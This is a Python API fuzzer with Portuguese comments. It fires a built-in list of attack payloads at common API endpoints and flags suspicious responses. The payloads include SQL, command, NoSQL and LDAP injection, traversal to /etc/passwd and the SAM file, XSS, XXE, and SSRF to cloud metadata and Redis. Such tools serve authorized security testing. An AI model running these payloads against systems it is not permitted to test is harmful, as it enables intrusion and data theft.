#!/usr/bin/env python3
"""
API Fuzzing Module
Fuzzing de endpoints de API com payloads maliciosos
"""

import requests
import re
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, urljoin, quote
import json
import time

class Colors:
    RESET = '\033[0m'
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'

class APIFuzzer:
    def __init__(self, base_url, threads=10, timeout=5):
        """
        Inicializa o fuzzer de API
        
        Args:
            base_url: URL base da API
            threads: Número de threads
            timeout: Timeout para requisições
        """
        self.base_url = base_url.rstrip('/')
        self.threads = threads
        self.timeout = timeout
        self.vulnerabilities = []
        self.errors = []
        
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Content-Type': 'application/json'
        })
        
        # Payloads para fuzzing
        self.setup_payloads()
    
    def setup_payloads(self):
        """Configura payloads de fuzzing"""
        self.fuzz_payloads = [
            # SQL Injection
            "' OR '1'='1",
            "1' UNION SELECT NULL--",
            "admin'--",
            "' OR 1=1--",
            
            # Command Injection
            "; ls",
            "| whoami",
            "&& id",
            "`whoami`",
            "$(id)",
            
            # Path Traversal
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            
            # XSS
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "javascript:alert(1)",
            
            # XXE
            "<?xml version='1.0'?><!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><foo>&xxe;</foo>",
            
            # SSRF
            "http://127.0.0.1:22",
            "http://169.254.169.254/latest/meta-data/",
            "file:///etc/passwd",
            "gopher://127.0.0.1:6379",
            
            # NoSQL Injection
            '{"$ne": null}',
            '{"$gt": ""}',
            '{"$where": "this.username == this.password"}',
            
            # LDAP Injection
            "*)(uid=*))(|(uid=*",
            "*))%00",
            
            # Type Confusion
            '{"id": 0}',
            '{"id": "0"}',
            '{"id": true}',
            '{"id": null}',
            
            # Buffer Overflow
            "A" * 1000,
            "A" * 10000,
            
            # Format String
            "%x%x%x%x",
            "%n%n%n%n",
            
            # Integer Overflow
            "2147483647",
            "-2147483648",
            "999999999999999999",
            
            # Special Characters
            "\x00",
            "\n",
            "\r",
            "\t",
            "\x0b",
            
            # Unicode
            "\u0000",
            "\uffff",
            "\u202e",  # Right-to-left override
            
            # Empty/Null
            "",
            None,
            [],
            {},
        ]
    
    def fuzz_parameter(self, url, param_name, param_value, method='GET'):
        """Fuzza um parâmetro específico"""
        results = []
        
        for payload in self.fuzz_payloads:
            try:
                if method.upper() == 'GET':
                    # Testa na query string
                    test_url = f"{url}?{param_name}={quote(str(payload))}"
                    response = self.session.get(test_url, timeout=self.timeout, allow_redirects=False)
                else:
                    # Testa no body (JSON)
                    test_url = url
                    try:
                        body = json.loads(param_value) if isinstance(param_value, str) else param_value
                        body[param_name] = payload
                    except:
                        body = {param_name: payload}
                    
                    response = self.session.request(
                        method.upper(),
                        test_url,
                        json=body,
                        timeout=self.timeout,
                        allow_redirects=False
                    )
                
                # Analisa resposta
                analysis = self.analyze_response(response, payload, param_name)
                if analysis:
                    results.append(analysis)
                    
            except requests.exceptions.RequestException as e:
                self.errors.append(f"Erro ao testar {payload}: {str(e)}")
            except Exception as e:
                pass
        
        return results
    
    def analyze_response(self, response, payload, param_name):
        """Analisa resposta para detectar vulnerabilidades"""
        issues = []
        
        # SQL Injection
        sql_errors = [
            'sql syntax',
            'mysql_fetch',
            'postgresql',
            'ora-',
            'sqlite',
            'sql error',
            'database error',
            'sqlstate',
            'sql exception'
        ]
        
        response_text = response.text.lower()
        response_headers = str(response.headers).lower()
        
        for error in sql_errors:
            if error in response_text or error in response_headers:
                issues.append({
                    'type': 'SQL_INJECTION',
                    'severity': 'HIGH',
                    'payload': payload,
                    'param': param_name,
                    'status': response.status_code,
                    'evidence': error
                })
                break
        
        # Command Injection
        cmd_errors = [
            'sh:',
            'bash:',
            'cmd.exe',
            'command not found',
            'cannot find',
            'system error',
            'permission denied'
        ]
        
        for error in cmd_errors:
            if error in response_text:
                issues.append({
                    'type': 'COMMAND_INJECTION',
                    'severity': 'CRITICAL',
                    'payload': payload,
                    'param': param_name,
                    'status': response.status_code,
                    'evidence': error
                })
                break
        
        # Path Traversal
        if 'root:' in response_text or '/etc/passwd' in response_text or 'boot.ini' in response_text:
            issues.append({
                'type': 'PATH_TRAVERSAL',
                'severity': 'HIGH',
                'payload': payload,
                'param': param_name,
                'status': response.status_code,
                'evidence': 'File content detected'
            })
        
        # XSS
        if payload in response.text and ('<script>' in payload or 'onerror=' in payload):
            issues.append({
                'type': 'XSS',
                'severity': 'MEDIUM',
                'payload': payload,
                'param': param_name,
                'status': response.status_code,
                'evidence': 'Payload reflected in response'
            })
        
        # SSRF
        if response.status_code in [200, 302, 301] and any(ip in response.text for ip in ['127.0.0.1', 'localhost', '169.254.169.254']):
            issues.append({
                'type': 'SSRF',
                'severity': 'HIGH',
                'payload': payload,
                'param': param_name,
                'status': response.status_code,
                'evidence': 'Internal resource accessed'
            })
        
        # Error Disclosure
        error_patterns = [
            r'error\s+\d+',
            r'exception',
            r'stack trace',
            r'at \w+\.\w+',
            r'line \d+',
            r'file.*\.php',
            r'file.*\.java',
            r'file.*\.py'
        ]
        
        for pattern in error_patterns:
            if re.search(pattern, response_text, re.IGNORECASE):
                issues.append({
                    'type': 'ERROR_DISCLOSURE',
                    'severity': 'MEDIUM',
                    'payload': payload,
                    'param': param_name,
                    'status': response.status_code,
                    'evidence': 'Error information disclosed'
                })
                break
        
        # Time-based detection (para blind vulnerabilities)
        if response.elapsed.total_seconds() > 5:
            issues.append({
                'type': 'TIME_BASED_VULNERABILITY',
                'severity': 'MEDIUM',
                'payload': payload,
                'param': param_name,
                'status': response.status_code,
                'evidence': f'Delayed response: {response.elapsed.total_seconds():.2f}s'
            })
        
        return issues[0] if issues else None
    
    def fuzz_endpoint(self, endpoint, method='GET', params=None):
        """Fuzza um endpoint completo"""
        print(f"{Colors.BLUE}[*]{Colors.RESET} Fuzzing endpoint: {endpoint} ({method})")
        
        url = urljoin(self.base_url, endpoint)
        all_results = []
        
        # Se não tem parâmetros, tenta descobrir
        if not params:
            # Tenta descobrir parâmetros comuns
            common_params = ['id', 'user', 'username', 'email', 'name', 'file', 'path', 'url', 'query', 'search', 'filter']
            params = {p: 'test' for p in common_params}
        
        # Fuzza cada parâmetro
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            
            for param_name, param_value in params.items():
                future = executor.submit(self.fuzz_parameter, url, param_name, param_value, method)
                futures.append(future)
            
            for future in as_completed(futures):
                try:
                    results = future.result()
                    all_results.extend(results)
                except Exception as e:
                    pass
        
        return all_results
    
    def fuzz(self, endpoints=None):
        """Executa fuzzing em endpoints"""
        print(f"{Colors.BLUE}[*]{Colors.RESET} Iniciando API Fuzzing em: {self.base_url}")
        
        if not endpoints:
            # Endpoints comuns para testar
            endpoints = [
                {'path': '/api/users', 'method': 'GET', 'params': {'id': '1'}},
                {'path': '/api/users', 'method': 'POST', 'params': {'username': 'test', 'email': 'test@test.com'}},
                {'path': '/api/search', 'method': 'GET', 'params': {'q': 'test'}},
                {'path': '/api/files', 'method': 'GET', 'params': {'file': 'test.txt'}},
                {'path': '/api/upload', 'method': 'POST', 'params': {'filename': 'test.txt'}},
            ]
        
        all_vulnerabilities = []
        
        for endpoint_config in endpoints:
            endpoint = endpoint_config.get('path', '')
            method = endpoint_config.get('method', 'GET')
            params = endpoint_config.get('params', {})
            
            results = self.fuzz_endpoint(endpoint, method, params)
            all_vulnerabilities.extend(results)
            
            if results:
                print(f"{Colors.RED}[!]{Colors.RESET} {len(results)} vulnerabilidades encontradas em {endpoint}")
        
        self.vulnerabilities = all_vulnerabilities
        
        print(f"{Colors.GREEN}[+]{Colors.RESET} Fuzzing completo! {len(all_vulnerabilities)} vulnerabilidades encontradas")
        
        return all_vulnerabilities

def main():
    """Função principal para uso via CLI"""
    import argparse
    
    parser = argparse.ArgumentParser(description='API Fuzzer')
    parser.add_argument('url', help='URL base da API')
    parser.add_argument('-t', '--threads', type=int, default=10, help='Número de threads')
    parser.add_argument('--timeout', type=int, default=5, help='Timeout em segundos')
    
    args = parser.parse_args()
    
    fuzzer = APIFuzzer(args.url, threads=args.threads, timeout=args.timeout)
    vulnerabilities = fuzzer.fuzz()
    
    if vulnerabilities:
        print(f"\n{Colors.RED}[!]{Colors.RESET} VULNERABILIDADES ENCONTRADAS:")
        for vuln in vulnerabilities:
            print(f"  [{vuln['severity']}] {vuln['type']} em {vuln['param']}")
            print(f"    Payload: {vuln['payload']}")
            print(f"    Evidence: {vuln['evidence']}")
    else:
        print(f"\n{Colors.GREEN}[+]{Colors.RESET} Nenhuma vulnerabilidade encontrada")

if __name__ == '__main__':
    main()

